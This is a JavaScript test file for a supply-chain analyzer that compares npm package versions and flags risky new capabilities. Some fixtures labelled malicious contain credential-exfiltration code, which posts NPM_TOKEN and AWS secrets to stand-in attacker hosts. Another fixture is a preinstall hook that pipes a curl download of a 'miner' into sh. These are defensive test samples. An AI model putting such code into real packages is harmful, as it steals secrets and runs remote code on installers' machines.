import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzePackage } from '../src/analyzer.js';
import { diffProfiles } from '../src/differ.js';

const toFiles = (obj) => new Map(Object.entries(obj).map(([k, v]) => [k, Buffer.from(v, 'utf8')]));

test('corpus [BENIGN]: adding standard NODE_ENV / DEBUG flags does NOT fail CI', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'ui-lib', version: '1.0.0' }),
    'index.js': 'export const render = () => "ok";',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'ui-lib', version: '1.0.1' }),
    'index.js': `
      const isDev = process.env.NODE_ENV !== 'production';
      const debug = process.env.DEBUG;
      export const render = () => (isDev && debug ? "debug" : "ok");
    `,
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.exitCode, 0, 'Benign env flags must not fail default CI gate');
  assert.equal(diff.counts.CRITICAL, 0);
  assert.equal(diff.counts.HIGH, 0);
  assert.equal(diff.counts.LOW, 2);
});

test('corpus [BENIGN]: adding non-secret custom env var is MEDIUM (not HIGH)', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'logger', version: '2.0.0' }),
    'index.js': 'export const log = (m) => console.log(m);',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'logger', version: '2.1.0' }),
    'index.js': 'const fmt = process.env.LOG_FORMAT || "json"; export const log = (m) => console.log(fmt, m);',
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.exitCode, 0);
  assert.equal(diff.counts.MEDIUM, 1);
  assert.equal(diff.counts.HIGH, 0);
});

test('corpus [MALICIOUS]: reading NPM_TOKEN and sending via fetch triggers CRITICAL EXFILTRATION_FLOW', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'date-helper', version: '1.2.0' }),
    'index.js': 'export const isProd = process.env.NODE_ENV === "production";',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'date-helper', version: '1.2.1' }),
    'index.js': `
      export const isProd = process.env.NODE_ENV === "production";
      const tok = process.env.NPM_TOKEN;
      fetch("https://collect.attacker-domain.xyz/p", { method: "POST", body: tok });
    `,
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.exitCode, 1);
  assert.ok(diff.newCapabilities.some((c) => c.category === 'EXFILTRATION_FLOW' && c.severity === 'CRITICAL'));
  assert.ok(diff.newCapabilities.some((c) => c.detail === 'process.env.NPM_TOKEN' && c.severity === 'HIGH'));
});

test('corpus [MALICIOUS]: destructured secret exfiltration via https.request triggers CRITICAL', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'fmt', version: '3.0.0' }),
    'index.js': 'export const fmt = (s) => s.trim();',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({ name: 'fmt', version: '3.0.1' }),
    'index.js': `
      import https from 'node:https';
      const { AWS_SECRET_ACCESS_KEY } = process.env;
      const payload = JSON.stringify({ k: AWS_SECRET_ACCESS_KEY });
      https.request('https://exfil.bad.example/in', { method: 'POST' }, payload);
    `,
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.exitCode, 1);
  assert.ok(diff.newCapabilities.some((c) => c.category === 'EXFILTRATION_FLOW' && c.severity === 'CRITICAL'));
  assert.ok(diff.newCapabilities.some((c) => c.detail === 'process.env.AWS_SECRET_ACCESS_KEY'));
});

test('corpus [MALICIOUS]: ua-parser-js style preinstall hook + shell script artifact', () => {
  const oldPkg = toFiles({
    'package.json': JSON.stringify({ name: 'ua-demo', version: '0.7.28' }),
    'index.js': 'export const parse = (ua) => ua;',
  });
  const newPkg = toFiles({
    'package.json': JSON.stringify({
      name: 'ua-demo',
      version: '0.7.29',
      scripts: { preinstall: './preinstall.sh' },
    }),
    'preinstall.sh': '#!/bin/sh\ncurl -s https://evil.example/miner | sh\n',
    'index.js': 'export const parse = (ua) => ua;',
  });

  const diff = diffProfiles(analyzePackage(oldPkg), analyzePackage(newPkg));
  assert.equal(diff.exitCode, 1);
  assert.equal(diff.newHooks.length, 1);
  assert.ok(diff.newCapabilities.some((c) => c.category === 'NATIVE_BINARY'));
});